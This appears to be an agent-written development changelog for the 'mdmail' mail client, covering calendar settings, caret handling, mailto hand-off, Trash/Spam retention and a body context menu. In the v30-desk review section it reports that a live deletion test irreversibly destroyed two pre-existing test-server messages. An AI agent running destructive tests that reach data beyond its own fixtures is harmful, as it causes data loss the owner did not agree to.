- Owner's tooltip note (dashboard ranked bars): the bar tip was drawn inside the row loop, so the next row's bar painted over it (the "blue dot" was row 2's fill). Every dashboard tip is now drawn after all panels in the shell's tip look (`ui::tips`: popup fill and line, 5 px corners, the mid shadow, 12 px text, the value muted): a ranked bar's tip above its own row (below when the top is in the way), centred on the pointer, its dot in the row's series colour; a chart's card beside the pointer, flipped at the right edge, above it when there is room, dots ringed in the card colour; the info tip under its mark; a new sparkline tip (value and time, a dot on the line). A tip going to another bar, chart or card cross-fades through the motion layer's popup slot (`Page::tip_fade`). Mockup states `tip-bars`, `tip-chart`; probes `admin-tip-bars*`, `admin-tip-chart*`.

## v29-parity: spec/parity.csv and ROADMAP.md re-checked (v29-parity, 2026-12-02)

- Every row of `spec/parity.csv` re-checked against main 056756d (code read; Settings rows also dumped from the demo app, `settings rows` on every page). Before: 202 done, 18 partial, 32 missing, 24 unverified, 42 wont-do (318 rows). After: 156 done, 60 partial, 59 missing, 6 unverified, 60 wont-do (341 rows; 23 new: AI-M07..M15, N-001, N-002, N-004..N-008, T-001..T-007). Owner's answers 2026-12-02 applied: focus outline, large targets, visual alerts and the rail account list dropped; settings link rows wont-do (one home per setting); date format region kept; printing cut entirely; N-003 (a calendar Schedule/Directory view) was a misreading of the Contacts items N-001/N-002 and is deleted. ROADMAP.md "Order from here" rewritten for 2026-12-02 (lanes, polish gate); history sections kept.
- Main finding: the Slint removal left a lot of backend with no UI path. Rows that were `done` in the Slint app and are `partial` now: invitation apply/remove, all-day cap, .ics import, webcal, folder subscribe/roles/icons/pin/mute/export/import, copy to account, TNEF on open, BIMI, External chip, sender pictures, templates insert/save, Files preview/conflicts/zip/new file, API keys, encryption at rest, rule editor, OS mailto hand-off (`instance::listen` never called).
- Dead settings (shown, do nothing): ten calendar rows plus Working days (read into `calendar::CalPrefs`, which `calendar_page` never uses; `settings_wiring_tests` only checks that a key is read), the four sender-picture rows, Label external senders, Underline misspelled words, Writing language, Show the directory, After export, Trash/Junk retention, spam Show for clean mail too. Read but not shown: nestedTags, subAddressDelimiter. Account storage meter rows are built but `settings_page::form_row` has no `meter` arm.
- Not run: cargo test (no code changed). The demo dump used a debug build in target-v29-parity, a throwaway profile and a background window (never came to the front).

## v30-calset: Settings > Calendar rows that now change the calendar (v30-calset, 2026-12-02)

Before: Limit visible hours, Visible hours, Hide non-working days, Working days, Light event colors, Timed events in month view, Free scrolling, Event hover preview, Tasks as their own app, Day starts at (and, found here, Show week numbers) were read into `calendar::CalPrefs`, but the page used none of them; `every_shown_row_is_read_somewhere` passed because a read is enough. Bulwark source: `Downloads/bulwark-1.21.2`.

- One way in: `calendar::cal_prefs_of(&Settings)` into `calendar_page::Page::apply_prefs` (the window's `cal_sync`; `open_calendar` now syncs, so a change in Settings shows when the Calendar is opened again).
- Limit visible hours / Day starts at / Day ends at (Bulwark use-display-hours.ts, calendar-display-range.ts, display-hours-controls.tsx): the Day and Week grids draw only start..end (an end not after the start shows the whole day, as `resolveDisplayHours`); rows grow to fill a taller pane (`fill_hour` = `fillHourHeight`); timed events wholly outside are counted per day by an up/down marker (`hidden_of` = `partitionByDisplayHours`) whose click shows the whole day scrolled to the first of them (`revealMinutes`), overlapping ones are clipped; the gutter left of the day names has the switch whole day / set hours (fold/unfold icons, tip "Show all hours" / "Show 09:00–17:00 only"). Drops, slots, the now line and the wheel follow the hours. Without a limit the grid opens an hour above Day starts at (07:00 for the default 08:00, as before and as the mockups); Bulwark opens an hour above the clock instead, mdmail keeps its own row's meaning. The end row is now labelled "Day ends at"; both rows say what they do. mdmail's default stays "not limited" (`ROW_DEFAULTS`).
- Hide non-working days / Working days (calendar-week-view.tsx:145): the Week view leaves out days outside Working days (`CalPrefs::shown_weekdays` = `resolveWorkingDays`: none or all seven keeps all); Day, Month and Agenda keep every day, as Bulwark. The week title names the first and last shown day. Working days also choose the shaded columns (was Mon–Fri fixed; Bulwark has no shading, the mockups do).
- Light event colors (event-card.tsx:93 eventFillStyle): on is the mockups' tint and bar; off fills blocks, all-day chips and month bars with the colour and writes on it in white or near-black (`on_color`), the mockups' `.ev.solid` / `.evchip.solid`.
- Timed events in month view (event-card.tsx:363): Bar is the mockup's chip (tint, dot, time with Show time); Colored text and Dot and text draw one-day timed events with no fill, the time where the chip is 88 px or wider, the title in the colour mixed with the ink (text) or a dot (dot); all-day and multi-day stay bars.
- Free scrolling (calendar-app.tsx:525): mdmail has no infinite scroller, so it steps: on, a wheel notch moves the month grid a week (the title and the shaded month follow its third row), Shift+wheel or a sideways swipe moves Day and Week a day, the agenda reads 30 more days at its end (to a year); the arrows and Today snap back to whole periods. Off: only the arrows move. New automation `wheel X Y DX DY`.
- Event hover preview (calendar-app.tsx:1016): resting on a grid block, all-day chip or month chip shows a card (title, when, place, calendar) after the chosen delay (`Timer::CalPeek`), at once for Instant, never for Disabled; none over dialogs, menus, a drag, or for the event whose details are open; a press, the wheel or leaving takes it away. Automation `cal rect ID`.
- Show week numbers (mini-calendar.tsx:232): a week-number column in the mini month.
- Tasks as their own app: dropped (owner 2026-12-02): gone from `ui/settings-schema.json` and the code. Bulwark 1.21.2 has no showTasksApp any more, and since v28-cal Tasks is the calendar's fifth view (key L).
- Test: `settings_wiring_tests::every_calendar_view_row_changes_the_calendar_page` takes every row under Calendar > Views and Working days, sets it with the row's own setter, draws the page (mockups demo data, `apply_prefs` as the window does, a hover or a wheel where the setting needs one) and fails when the picture equals the default's or a row has no case. Checked: with `apply_prefs` ignoring tint, hover and hidden days it fails naming those rows. Page tests: limited hours (counts, markers, reveal, switch), hidden days only in Week, free-scroll ranges on/off, preview delays, solid ink.
- Checks: full `cargo test` 1795 passed, 0 failed; `cargo build --release` 0 warnings; mockshot cal-week/month/day/agenda/tasks/event-editor light and dark 67/67 probes pass (the default look is unchanged: opens at 07:00, tinted), never came to the front. Demo (MDMAIL_DEMO=mockups, throwaway profile, background window), each setting changed through `settings set` and the Calendar reopened, light and dark: `review/img/v30-calset/` (hours-default, hours-limited-9-17[-day], daystart-10, nonworking-hidden[-mon-thu], workdays-wed-off-shaded, tint-on/off-week/month, month-timed-bar/text/dot, freescroll-on/off-month-2-notches, freescroll-on/off-week-shift-wheel, hover-preview-default/off, week-numbers-on, settings-calendar-page).
- Not done: no pixel-continuous scroll (steps instead); the preview has no 300 ms grace when the pointer leaves (Bulwark keeps it a moment so it can be reached; ours shows no buttons); the agenda rows take no preview (Bulwark's agenda has none either); Bulwark opens a whole-day grid an hour above the clock, we keep Day starts at.
- Review round (Opus): a drag measures its grab from the event's real start, so an event that begins above limited hours keeps its minutes when moved (07:30 stays 07:30, a quarter-hour nudge gives 07:45); the hidden-events markers sit in 24 px strips above and below the hours (`MARK_H`), never over an event; the agenda's end is measured as drawn (`agenda_height`/`agenda_max`, the 36 px headings counted) for the wheel and for free scrolling's next 30 days, and its empty text names the days it covers; the preview goes on pointer leave, focus loss, right-click and reopening the Calendar, stays 300 ms after the pointer leaves its event and while the pointer is on the card (a press on it selects the event), and agenda rows have it too (the card under the row); hidden days: today always stays, New and `c` land on a shown day, a hidden day picked in the mini month opens as a Day and hidden days are not marked there, Shift+wheel steps over them, the title says "Weekends hidden" (or the days); an empty or full Working days choice shades nothing; the wheel over the sidebar no longer moves the month; the end of the day reads 24:00; coloured-text month titles are moved towards the ink until 4.5:1 (`readable_tint`, both themes). Text and dot month styles keep showing the time whatever Show time in month view says: Bulwark's EventCard span style shows it unconditionally (event-card.tsx:395). Tests for each (the drag test fails on the old code with 08:00).
- Review round checks (after merging origin/main 85282f0): full `cargo test` 1834 passed, 0 failed; release 0 warnings; `mockshot --all` 116/117 screens pass, all calendar screens light and dark included (shell-dialog-confirm fails as its probe file says until a step opens that dialog; mail-reader-banners and shell-toasts-light timed out once under load and pass on a rerun), never came to the front. Shots: `review/img/v30-calset/r2-*` (hours-limited-10-17-markers, hover-agenda, nonworking-hidden-hint, nonworking-today-kept, month-timed-text-contrast; light and dark) and a fresh hover-preview-default. `cal rect` now also finds agenda rows.
- Recheck (Opus): a double click on the preview card opens its event's editor and a right click on it opens its event's menu (not what lies under the card); the agenda card sits right of the row's text, level with the row (above it when the text is too long), so the next row's title stays clear; the Week hint says "... hidden except today" when today is a kept day off; a drop on the markers' strip above limited hours lands on their first hour (it is not the all-day strip). Tests for each (the double-click test fails without the fix).
## v29-clickcaret: the caret goes where you click, in every single-line box (v29-clickcaret, 2026-12-02)

Owner bug: in most single-line boxes a click only focused the box; the caret did not go where the pointer was, and Shift+click, double/triple click, drag-select, edge scrolling and the right-click edit menu were missing or uneven. The toolkit's `textfield::FieldInput` does all of it; mdmail did not give it the presses.
- `ui/textin.rs`: fields a page owns (the page keeps its keys: Enter, Tab, Escape, suggestion lists, digit filters). `Fields` (per page: `text_at` gated by the page's popups, `text_focus`, `text_slots` with each field's FieldInput and drawn rect, `text_edited`, `text_menu_open`). `before` (an open edit menu takes every event, a field's drag takes the moves, Shift+F10 opens the menu at the caret), `after_press` (after the page's own press decided the focus, the focused field's input places the caret / counts clicks / opens the menu on a right press; the others hear a press elsewhere), `timer`, `draw_menus` (`elevation::draw_field_menu`), `cursor` (I-beam). Framed, token (guests: only text hits, tokens and remove buttons stay the page's) and bare TextField (shortcuts filter) fields.
- Newly routed: calendar editor title, place, guests, custom repeat N and count (digits kept after a paste); calendar task field and RSVP note; task panel title and step; Files name (view and picker; a press no longer selects the whole name); shortcuts sheet filter; admin action form fields (merged from main; their clear button now clears: the press held it, nothing let it go); Settings text rows on the form's shaped route (`Page::press_with/release_with/pointer_move_with`, `Form::text_scroll_deadline` on `mdmail.field.settings-row`) with a right-click / Shift+F10 edit menu in the window's menu (`Pick::Edit`, `Form::context_menu`/`apply_context_action`); the command palette's query on the toolkit's pointer route (`pointer_press`, `secondary_press`, `key_with_menu`, `text_deadline` on `mdmail.field.palette`).
- Already routed with `FramedField::on_event` (kept): title-row search, Filters panel From/Words, composer To/Cc/Bcc/Subject, find bar and sender override, sign-in, contacts search/group name/group add/editor fields, folder rename (toolkit `Rename`).
- Every FieldInput has a timer of its own (`textin::input(name)`, `mdmail.field.*`; the contacts editor's rows via `textin::timer_name`), and every TextArea too (`mdmail.area.*`). With the shared default name the search box's `on_timer` (asked first) took every box's edge-scroll timer: a drag held past the end of the Subject stalled after a step (checked on main: `X` landed mid-text; now `X END`). Timers now also reach the composer find and sender boxes, the settings search, contacts, the notes and the admin message (`window/textboxes.rs`).
- Menus that opened unseen are drawn: the settings search's, the settings multi-line editor's, the calendar and task notes' and the admin message's (`area_menu_look` + `draw_area_menu`). Page edit menus count as popups (`Popups::field_menu`), so nothing under them lights up.
- Blink: presses restart it (window.rs already restarts on every press); `before` restarts it on a taken drag/menu event.
- Automation: `textbox` (the box with the keyboard: text, caret, selection, rect, menu open).
- Tests: `calendar_editor::the_title_takes_the_pointer_where_it_lands` (click places the caret at the shaped stop, Shift+click extends, double = word, triple = all, on the drawn rect), `a_dialog_over_the_editor_keeps_the_pointer_off_its_fields` (custom repeat dialog gating, digits after paste, unique timers), `files_page::a_press_on_the_name_puts_the_caret_there_instead_of_selecting_it_all`, `settings_page::a_text_row_takes_the_pointer_where_it_lands_and_has_an_edit_menu` (shaped double click + Cut takes the word), `textin::a_timer_name_made_at_run_time_is_kept_once`.
- Verified in demo (mockups, throwaway profile, background window, never in front): calendar title, task field, Files name, shortcuts filter (all with `textbox`: click mid-text puts the caret there and typing lands there, double = word, triple = all, drag selects, right-click menu, Escape closes only the menu); settings text row and palette (pictures); guests text, Shift+F10, task panel title, admin form field, clear buttons, dark menu; edge drag on calendar title and composer Subject, before (main build) and after. Shots: `review/img/v29-clickcaret/` (strip-*.png before | after, edge-before/after.png, guests-menu-dark.png, admin-form-menu.png).
- Not verified live: Shift+click (the automation sends no modifiers; unit test only), RSVP note, task step, Files picker name, custom repeat boxes (same code path as the verified ones).
- Mockshot `--all`: 114 screens; shell-dialog-confirm fails B3.footer-top, B3.footer-h, B3.danger-button, as on main (checked with the main builds mdmail-caret and mdmail-smart2); mail-reader-banners and shell-toasts-light timed out under load in the full run and pass on a rerun; mdmail never came to the front. Nothing new.
- Toolkit asks: (1) `Palette` edit menu look or accessor (`set_edit_menu_look` / `edit_menu_mut`): its query box's menu keeps the toolkit's own shadow, not `elevation::draw_field_menu`'s; (2) `TokenField::on_event`/`on_timer` like `FramedField`'s (mdmail routes it by hand with `Layout::input_area`); (3) a unique default timer name per `FieldInput`/`TextArea` (the shared default silently steals edge scrolling); (4) a test `Cx` (host harness) so apps can unit test `on_event` routing; (5) `settings::Form` read access to a text row's field (caret, selection) for tests.

### v29-clickcaret review fixes (Opus review)
- A page's text box menu or drag outlived its view: `popups().field_menu` stayed true in the next view (Calendar Tasks field menu open, Ctrl+1: no hover or tooltips in Mail, the HTML message a still). `text_view_check` (`window/textboxes.rs`, after every event and before every frame) ends the drags, menus and timers of the views left (calendar fields and notes, Files, the picker and composer boxes when Mail is left, contacts `Page::text_cancel`, settings search/rows/editor, admin); `text_menu_open` counts only the shown view's pages, the composer's menus only in Mail. Demo: the scenario above, previous lane exe: no tooltip; now `shell` says `field_menu: false` and the Archive tooltip shows (`review/img/v29-clickcaret/ctrl1-before-after.png`). Automation `shell` reports `field_menu`.
- The settings multi-line editor's timer reaches it (`settings_timer`). The calendar editor has no field with the keyboard while it saves. A right press on an editor field gives it the keyboard (`Editor::focus_text`) without the left-press path, which held a guest chip's remove button for the next left release.
- Tests: `a_right_press_on_a_guest_chip_holds_nothing_and_a_saving_editor_edits_nothing`, `leaving_the_page_closes_a_fields_edit_menu`.
- Merged origin/main 85282f0 (v29-thread, v29-parity): no new single-line fields.
- Mockshot `--all` after the merge: 117 screens; only shell-dialog-confirm fails (B3.footer-top, B3.footer-h, B3.danger-button, as on main); mdmail never came to the front.

## v30-desk: mailto handoff, API keys and encryption at rest, storage meter, dead settings, start at login (v30-desk, 2026-12-02)

From the parity audit (bugs and dead settings).
- mailto: links reach a running mdmail again. Since the Slint removal the window never called `instance::listen`, so a later launch found no instance file, could not forward and stopped at "already running", and a cold start with a link ignored it. Now `Shell::start` listens (`instance-<port>.json` per automation port as before) and each link hops to the UI thread (`system::mailto_arrived`): the window is shown (`show_main`; restored from the tray or minimised), comes forward outside a test (the launching process passes its foreground right with `AllowSetForegroundWindow`; when Windows still refuses, the taskbar button flashes, `FlashWindowEx`), and the composer opens with To, Cc, Bcc, subject and body. A link arriving before the session (cold start, restoring, signed out) waits in `Shell::mailto` and opens after `session_up` or the demo's start; signed out the status says to sign in. `instance::cleanup` runs at exit. Test: `a_later_launch_hands_its_link_to_the_listening_instance` (listen, the OS's quoted "%1", forward, parse, cleanup) besides the existing loopback tests; a second-process run in the demo (below).
- API keys and Encryption at rest never showed: `security::rows` showed them only with `State::advanced` (Bulwark keeps them behind "Show advanced settings": `AdvancedOnly` and the advanced Encryption section). mdmail has no such switch since v28-settings (no row, `tab_models` ignores it) and the window's `Page::load` never set the flag, so nobody could see them. Now they show whenever the server offers them (`api_keys_available`, `crypto_available`), the flag is gone, and the settings search finds server rows too (`Page::rows_of`: "api keys" opens Privacy & security). They need a server session, not the keystore: in the demo both sections show with a "Needs a server" value row and why (`server_settings::offline_rows`). Test: `api_keys_and_encryption_at_rest_show_and_are_found`, `security` rows test. Deviation from Bulwark: not advanced-only (no advanced mode here). Not run against a live account (the management capability of the local Stalwart test accounts was not checked in this lane).
- Account > Storage usage: `server_settings::quota_rows` built a "meter" row that `form_row` dropped. Now it is an action row with its help line ("2.1 GB of 10 GB used") and the page draws the 220 x 4 px bar over the control (`Page::draw_meters`, `slider::draw_progress`, kit `.progress`); no bar without a limit. The demo's settings carry `demo::mail_quota_objects`. Test: `the_storage_meter_is_a_row_with_its_bar`.
- Show the directory (Contacts): the Contacts view has no Directory list, so the row is in `settings::NOT_APPLICABLE` with the reason (N-002 waits for the owner); `contacts_x`'s reader stays.
- After export (Files): nothing saved a message as .eml in the new UI, so `dlnames::post_export` was dead. The reader's More menu has "Save as .eml…" (Bulwark useEmailExport): the name by the file name settings (`dlnames::eml_save_name`), the server's blob (`Client::download`, saved with the Internet zone mark), then Archive or Delete as the setting says; a cancelled or failed save does neither. The demo writes a small .eml from the message.
- Trash and Junk retention: Stalwart's expunge of Trash/Junk is `expunge-trash-after`, a server-wide admin setting JMAP does not offer a user, so mdmail cleans up on sync (`src/retention.rs`, `system::retention_check` on folder reloads, at most every 30 min, live sessions only). Rules (unit tested): only the Trash/Junk found by role; only messages in that folder and no other; received and first seen there by mdmail more than N days ago (a per-account record in `retention/<account>.json`; first seen is never before the move, so nothing goes sooner than the setting says); a message the server reports changed since the last look (Email/changes since the saved state: moved out and back while mdmail was closed, or marked) starts again, and when the server cannot tell, every record starts again; 0/empty: off and the record dropped. The first deletion under a setting value asks (the folder-menu confirm dialog: "Delete old mail in Trash? N messages have been in Trash for more than 30 days…"); the answer is kept per account, folder and value (No: nothing until the value changes). Just before deleting, the messages are read again, chosen again and any changed since are left. Each deletion is told on the status line. The rows' help now says so. Not done: Bulwark's retention line in the Trash/Junk header (`glance::retention_for` is still not drawn). Not run against the live server in this lane.
- Start at login: the toggle showed the saved setting, never Windows. Now (default profile, outside tests and automation) it shows whether the HKCU Run value `mdmail` starts this exe with `--autostart` and Task Manager's Startup apps has not turned it off (`platform::autostart_active`, `win::startup_disabled`); turning it on writes the value and removes a StartupApproved "off". Tests: a throwaway HKCU key round-trip (`a_string_value_round_trips_in_a_throwaway_key`), the StartupApproved flag. The real Run key was not written (owner's machine).
- Checked: `cargo test` 1800 passed; release 0 warnings; privacy check clean. Two-process run in the background demo (throwaway profile and folders, port 8977): the second launch with a mailto: link exited 0 in 0.02 s and the running window's composer held To bob@, Cc carol@, subject and the two-line body; after quit the instance file was gone; a cold start with a link opened its composer; no foreground moments. Save as .eml in the demo wrote the file and After export = Archive archived the message. mockshot --all: 112/114 screens pass, as main d5bc9c0 (shell-dialog-confirm 1/4 there too); compose-identities-light failed once (flyout not open) and passed 13/13 on a rerun. Screens: review/img/v30-desk/.
- spec/parity.csv: G-029, G-030, G-057, G-089, G-101, S-keyless-005, S-showContactsDirectory (wont-do, hidden), S-postExportAction, new S-retentionTrashDays/S-retentionJunkDays. Based on main's file: the brief's v29-parity branch was not in the repository or on origin.

### v30-desk review fixes (Opus review; retention deletes for good)

1. Retention starts only from the user's own act in mdmail: setting the days in mdmail's Settings asks at once (`system::retention_set_here`), or the Trash/Junk note's "Turn on" (`retention_offer`). The yes is kept on this computer per role and days (`retention/consent.json`, never synced, `retention::enabled`); a value from settings sync or an import (Bulwark's was only a note) only shows the offer; another number needs another yes; 0 turns it off. No question ever comes from a sync. The dialog (`folder_menu::careful`): Cancel is the default (accent, keyboard ring), Enter and Escape are Cancel, nothing is taken for 500 ms after it shows (`ASK_SETTLE`), a double click's second press is nothing, and no keeps nothing. The Trash/Junk head shows the line (Bulwark's notice once on, "Delete messages here after N days? Turn on" before) in the chip row's place (`searching::draw_retention_note`).
2. The destroy carries `ifInState` = the state of the re-read (`retention::destroy_in_state`; each chunk the previous answer's newState); a stateMismatch stops it and the next look tries again. Not while the account's writeq lane has writes waiting (`Queues::pending_for`).
3. Changes through `Client::changes` (Stalwart's backwards states as None: every record starts again).
4. Clock: `Client::server_now` from the HTTP Date of the last answer; nothing is deleted when this computer is more than 10 min ahead of it, the server sent none, or the clock is before the last look (stored as `lastLook`); a clock that went back stops the look and says so.
5. Roles read fresh in every look (Mailbox/get, not the 300 s cache); apply checks the role still is that folder; records keyed `role:folderId`.
6. One record file per account named by SHA-256 of `state_key()` (first 16 bytes, hex).
7. One process-wide lock around read-change-write of the files; the answers in their own file; one look at a time (`LOOKING`).
8. After export acts only while the session the message was saved from is still the one shown.
9. Start at login: a settings import or reset writes the Run value but never removes a Startup apps "off"; only the user's flip on does (`set_run_value(.., by_user)`).
10. mailto: `AllowSetForegroundWindow` only after the running mdmail's greeting matched.
11. `Client::destroy` says how many went when a later chunk fails; retention's own deletes report deleted and why they stopped, and the folders and list are read again.
- Tests: `retention` (consent, clock, record file name, ifInState and re-check on a fake server, partial destroy), `folder_menu::careful_tests`, `writeq::an_accounts_waiting_writes_are_counted_on_their_own`, `win::only_the_users_own_flip_undoes_a_startup_apps_off` (throwaway HKCU keys), `jmap::http_dates_read`. Live (`retention::tests::live_retention`, ignored; local Stalwart, alice, 1 day, backdated imports): only this test's old Trash-only and Junk-only messages went; one also in the Inbox, a new one, an Inbox one, one moved out and one moved out and back between the look and the delete stayed; the test's messages are removed after. Stalwart sends a Date header.
- Incident in the first live run: the test backdated every first-seen record, so 2 older messages that were already in alice's Deleted Items and Junk Mail on the local test server were deleted too. They could not be restored (Stalwart's deleted-item archive is Enterprise-only there). The test now backdates only its own messages and asserts the plan is exactly them.
- Merged origin/main 85282f0 (v29-thread, v29-parity): the More menu keeps Save as .eml, Download all and Expand/Collapse all; parity rows re-applied on v29-parity's file (G-029, G-030, G-057, S-keyless-005, G-089, G-101 done; S-showContactsDirectory wont-do; S-postExportAction done; N-008 partial; new S-retentionTrashDays/JunkDays).

### v30-desk recheck fixes (Opus recheck)

- A. Clock: a look stamps, writes and deletes nothing unless the server's time is known and this computer's is within 10 min of it either way and not before the last look (`clock_ok`, checked in `scan` before anything is written; a clock behind would have made first-seen times look older). Test `a_clock_behind_stamps_nothing_and_ages_nothing` (fake server: 3 days behind and ahead refused with no file written; corrected, nothing due at 29 days, due at 30).
- B. The yes is per account: `consent_key(account, role)` (a hash of `state_key`, no address in the file) with its days; the question names the account ("robin@example.com: messages in Trash for more than 30 days ..."); a synced value or another account's yes never deletes. Setting the days to 0 drops every account's yes for that folder.
- C. The files' lock is taken only around a file read or write, never across a request; `consent()` reads its file without holding `CONSENT` (no lock-order cycle); `LOOKING` keeps scans and deletions single (apply takes it too). The UI thread only ever waits on a file read.
- D. A deletion that stopped (mail changed, writes waiting) is tried again after 5 min (`RETRY_AFTER`, `look_again_after`), not at every folder reload.
- E. Writes waiting for the account are checked before every destroy chunk (`destroy_in_state(.., may_go)`). Test `writes_waiting_stop_the_next_chunk`.
- Nit: the `went_back` doc comment is back on `went_back`.
- Merged origin/main 2519f7e (v29-consist): the retention question uses the shared confirm dialog (`ui::confirm`, Cancel the default choice: Enter answers Cancel, Tab/arrows move, a double click's second press is nothing) and keeps its 500 ms input hold (`folder_menu::settling`). Junk is called Spam in the app now: the row "Spam retention (days)", the note and question say Spam.
- Checks: cargo test 1848 passed (7 ignored); release 0 warnings; privacy check clean; mockshot --all 133/134, the one failure shell-dialog-confirm (its probe file has no step that opens the dialog, failing on main too); no foreground moments.
- Final-check fixes: (1) a look runs, asks the server anything or can say "paused" only for a folder this account said yes to at the current days (`scan` returns at once otherwise and drops the record); the paused status now reads "Trash and Spam retention is paused: this computer's clock is behind or ahead of the mail server's, or the server did not say its time. Nothing is deleted until they agree." (2) Any save of the settings with a folder's days at 0 (the page, settings sync, an import, a reset) drops every account's yes for that folder (`Settings::save` -> `retention::settings_saved`), so a later value, the same number too, asks again. Tests `without_a_yes_for_these_days_nothing_is_asked_of_the_server`, `days_going_to_zero_from_anywhere_forget_every_yes`.
- Live (`live_retention`, alice): the plan is asserted to be exactly the test's own messages before any delete; only its old Trash-only and Spam-only messages went. A first try of the reworked test hung (its own lock taken twice) after importing its 7 messages; they were removed by their tag, the test fixed, and alice's folders are back to Inbox 2, Archive 2, Sent 8, Trash and Spam 0.

## v29-bodymenu: the message body's own right-click menu (v29-bodymenu, 2026-12-02)

Owner: "still no context menu on mail body". WebView2's menu is off in the reader's page (`webview::lock_down`, it offered Save page as and Print on untrusted mail) and nothing replaced it; a plain-text message (drawn by the reader, not in the page) got the message menu (Mark, Move, Delete), not a body menu.
- `ui/body_menu.rs` (pure): the page script `JS` (in the shell after `SHELL_JS`; the shell's `fix` calls `__bb.menuAttach(doc)`, `show` tags each frame with its show number `_s`, `__bb.cur()` gives the frame on screen), the report's validation (`parse`), the rows (`entries`), the commands (`BodyCmd`), which page asked (`BodyPage::Reader` / `Card(id)`), the picture bytes and the clipboard (arboard: Unicode text and pictures).
- Page side: a trusted `contextmenu` in the message document is cancelled and posted as `ctx:{json}` on the shell's IPC (selection, link href + text, picture src + loaded, in a quote, point, keyboard or pointer). Reads go through prototype members saved before any message exists, as the shell's do. Pointer or keyboard: a right button down/up in the last 1.5 s is the pointer, else the menu is placed under the selection or the focused element (the Menu key). `menuKey` (Shift+F10, from the app), `selectAll`, and for the automation `ctxAt`, `selectText`.
- Validation (`parse`): the report at most ~12 MB, the selection 1,000,000 characters (cut, said in the toast), control characters out; links http/https with a host and no white space (4096 max) or `mailto:` that `crate::mailto` reads with a plain address; pictures raster `data:image/{png,jpeg,gif,webp,bmp};base64` (8 MB, no SVG) or http/https; anything else is dropped (no link, no picture rows). The report must be of the frame on screen (`seq == rx.revealed`). Nothing from it is run: links go through `WebEvent::Link` (the click path: `webview::link_action`, nothing while a reported message's links are off, the demo only says it), text to the clipboard, a quoted search phrase (quotes taken out, 100 chars) or a reply quote.
- Rows (`entries`): link: Open link, Copy link address, Copy link text; mailto: Compose to ADDRESS, Copy address, Add to contacts (Contacts opens a new contact with the address, the name only when the link text looks like one: `name_of`); picture: Copy image, Save image as..., Copy image address (remote only); Copy and Save are off for a remote picture unless the message's remote content loads and the page has it (never fetched while blocked; when allowed, fetched on a worker: http/https, 20 MB, 20 s, raster only, decoded within 12000 px / 256 MB); selection: Copy, Reply quoting selection, Search mail for "...", Select all; nothing of these: Select all, Reply, Reply all, Forward. There is no source view or print in this UI, so neither is offered. Groups in that order, each after a rule; message text in labels is escaped for access keys.
- Window (`window/body_ctx.rs`): the window's menu (`Pick::Body`), so the same look (rows, `elevation` shadow, fade) and the page is parked under it with its still. The menu takes the keyboard (the page's focus goes to the window); Escape or a click beside it gives the page the keyboard back, and so do the copies and Select all; Open link, Compose, Search, Reply, Add to contacts go where they lead. Shift+F10 with the reader focused: the page's menu at its selection (or the text body's at its caret line); the Menu key reaches the page as its own `contextmenu`. The plain-text body (`reader_pane::on_text`) gets the same menu (Copy and Select all on the reader's own selection).
- Reply quoting selection: `compose::quote_only_next(text)` before `compose_answer`; `compose::start` takes it (only for Reply / Reply all) and quotes that text alone, the quote shown open; it is cleared after the call so a reply that could not start does not keep it.
- Demo: `MDMAIL_DEMO=mockups-html` makes the digest (row 2) an HTML page with a web link, a mailto, an inline picture, a blocked remote one (loopback discard port) and a quote. Automation: `body` (probe), `body at X Y`, `body select TEXT`, `body key`, `body text X Y`, `body choose LABEL`.
- For v29-thread (per-message card pages): include `body_menu::JS` in the card shell after its own script and call `__bb.menuAttach(doc)` from its `fix` (and give `__bb.cur()` and the frame's `_s`), parse `ctx:` with `body_menu::parse` in the card's IPC handler and send `WebEvent::Body` keyed by the card (the window calls `body_hit(cx, BodyPage::Card(id), hit)`), and fill the `Card` arms in `window/body_ctx.rs`: `body_page_slot` (the card's page rect on screen), `body_page_current` (its show number), `body_page_js` and `body_page_focus` (its view). Links off and remote content per card: `body_hit`/`body_image` read the reader's (`crate::current_state`, `mailview::links_off`); per-card state has to be passed there.
- Toolkit ask: `KeyName` has no Menu (Apps) key, so the native window cannot open the text body's menu from it (Shift+F10 works; inside the page the Menu key works).
- Not verified: a real mouse right-click (automation drives `__bb.ctxAt`, the same function the trusted `contextmenu` calls).

### v29-bodymenu review fixes (Opus security review, no blockers)

1. Stale page: a report counts only when its show is the latest asked for and revealed (`rx.seq == rx.revealed == web.seq()`) and the reader still shows the page's message (`body_page_show`, `report_current`); the menu remembers its show and message (`BodyUi.at`) and a command checks them again (`body_still`), so while message B loads A's page opens nothing, and a menu of A never acts with B's state. Test `only_the_latest_revealed_show_opens_a_menu`.
2. Copy image: the size is read from the header first (`into_dimensions`), over 40,000,000 pixels is refused before decoding, and the decoder's allocations are capped at the picture (up to 16 bytes a pixel) plus slack; the RGBA copy is made after (`decode_rgba`, `pixels_ok`). Test: a PNG header claiming 12000 x 12000 grey is refused.
3. Broken reports: the script's cut drops a trailing high surrogate (`cut`, the selection too); the report's keys come in a fixed order (point, link, then selection and picture) and a report over the budget drops its picture, then its selection. `parse` reads a report it cannot read whole (over `MAX_REPORT`, a lone surrogate) by its head: the point and the link, else the point alone (`Hit.partial`), so the menu still opens.
4. Remote picture fetch: `feed_guard::follow` (the calendar feeds' guard): every address, the first and each redirect, refused when it is or resolves to loopback, private, link-local, unique-local, CGNAT or the like, the connection pinned to the checked addresses; the system's proxy when it has one (`platform::proxy_for`: WinHTTP with the user's settings, their proxy script and WPAD as WebView2 follows them, then the fixed proxy and its bypass list; the name is still checked locally first, and a name that does not resolve locally is refused); the page's own user agent (`ICoreWebView2Settings2::UserAgent`, `body_menu::set_user_agent`); never a name and password. Still only when the message's remote content loads and the page has the picture.
5. Bidi and invisible format characters (U+00AD, U+061C, U+180E, U+200B-200F, U+202A-202E, U+2060-2064, U+2066-2069, U+FEFF, U+FFF9-FFFB): an address with one (raw or percent-encoded, in any recipient) is no mail link, a web link with one is no link; selection, link text and labels lose them (`clean_text`, `short`). Compose to shows "+N more" for other recipients and "with subject / with text" as its hint.
6. Nothing special under the pointer: Select all, then the message menu's own rows (`reading::message_menu_items`, extracted from `context_menu`: Reply, Reply all, Forward, Mark, Star, Move, Tag, Archive, Spam, Delete, Report phishing, Find emails from), in the page and in a plain-text body alike; `rx.menu_for` is the page's message. Choosing one of them ends the body's menu without handing the keyboard back (`body_other_pick`).
7. Save image: the bytes are fetched or decoded first and typed by their signature (`sniff_ext`), never by the address or Content-Type; the save dialog then offers that type and a name with it (`image_name`). Inline base64 with or without padding (`data_bytes`).
8. The page's keyboard always goes to the window while the menu is up (`focus(false)` for every page menu), so the arrows, Enter and Escape are the menu's.
